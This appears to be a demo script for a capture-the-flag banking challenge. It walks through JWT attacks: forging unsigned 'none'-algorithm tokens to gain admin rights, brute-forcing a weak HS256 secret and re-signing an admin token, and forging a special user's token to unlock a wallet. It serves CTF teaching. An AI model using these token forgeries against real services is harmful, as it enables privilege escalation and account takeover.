#!/usr/bin/env python3
"""
Quick demo of the QuantumBank CTF Challenge
Tests the main functionality and vulnerabilities
"""

import jwt
import json
import base64
import time

def demo_jwt_vulnerabilities():
    print("🔍 QUANTUMBANK CTF - JWT VULNERABILITY DEMO")
    print("=" * 50)
    
    # 1. Create a normal user token
    print("\n1. Creating normal user token...")
    normal_payload = {
        "sub": "alice",
        "admin": False,
        "user_id": "usr_001",
        "iat": int(time.time()),
        "exp": int(time.time()) + 3600,
        "bank": "QuantumBank"
    }
    
    secret = "quantum"  # Weak secret from the app
    normal_token = jwt.encode(normal_payload, secret, algorithm="HS256")
    print(f"Normal token: {normal_token[:50]}...")
    
    decoded = jwt.decode(normal_token, secret, algorithms=["HS256"])
    print(f"Admin status: {decoded['admin']}")
    
    # 2. Demonstrate None Algorithm Attack
    print("\n2. Demonstrating None Algorithm Attack...")
    
    # Create malicious payload
    malicious_payload = {
        "sub": "alice",
        "admin": True,  # Escalated privileges!
        "user_id": "usr_001",
        "iat": int(time.time()),
        "exp": int(time.time()) + 3600,
        "bank": "QuantumBank"
    }
    
    # Create none algorithm token
    header = {"typ": "JWT", "alg": "none"}
    header_b64 = base64.urlsafe_b64encode(json.dumps(header).encode()).decode().rstrip('=')
    payload_b64 = base64.urlsafe_b64encode(json.dumps(malicious_payload).encode()).decode().rstrip('=')
    none_token = f"{header_b64}.{payload_b64}."
    
    print(f"None algorithm token: {none_token[:50]}...")
    
    # Decode without verification (simulates vulnerable server)
    decoded_none = jwt.decode(none_token, options={"verify_signature": False})
    print(f"Admin status after attack: {decoded_none['admin']} ✅")
    
    # 3. Demonstrate Secret Brute Force
    print("\n3. Demonstrating Secret Brute Force...")
    
    common_secrets = ['secret', 'password', 'quantum', 'admin2019', 'key']
    
    for secret_attempt in common_secrets:
        try:
            jwt.decode(normal_token, secret_attempt, algorithms=["HS256"])
            print(f"✅ Secret found: '{secret_attempt}'")
            
            # Create admin token with found secret
            admin_payload = normal_payload.copy()
            admin_payload['admin'] = True
            admin_token = jwt.encode(admin_payload, secret_attempt, algorithm="HS256")
            print(f"Admin token created: {admin_token[:50]}...")
            break
        except jwt.InvalidSignatureError:
            print(f"❌ Wrong secret: '{secret_attempt}'")
            continue
    
    # 4. Demonstrate Quantum Wallet Access
    print("\n4. Demonstrating Quantum Wallet Access...")
    
    quantum_payload = {
        "sub": "quantumbot",  # Special user!
        "admin": True,
        "user_id": "usr_quantum",
        "iat": int(time.time()),
        "exp": int(time.time()) + 3600,
        "bank": "QuantumBank"
    }
    
    # Using none algorithm for quantum access
    header = {"typ": "JWT", "alg": "none"}
    header_b64 = base64.urlsafe_b64encode(json.dumps(header).encode()).decode().rstrip('=')
    payload_b64 = base64.urlsafe_b64encode(json.dumps(quantum_payload).encode()).decode().rstrip('=')
    quantum_token = f"{header_b64}.{payload_b64}."
    
    print(f"Quantum token: {quantum_token[:50]}...")
    
    decoded_quantum = jwt.decode(quantum_token, options={"verify_signature": False})
    print(f"User: {decoded_quantum['sub']}")
    print(f"User ID: {decoded_quantum['user_id']}")
    print("🏆 This token would unlock the Golden Bitcoin Wallet!")
    
    print("\n" + "=" * 50)
    print("DEMO COMPLETE - All vulnerabilities demonstrated!")
    print("Run 'python quantum_bank.py' to start the full challenge")
    print("=" * 50)

if __name__ == "__main__":
    demo_jwt_vulnerabilities()
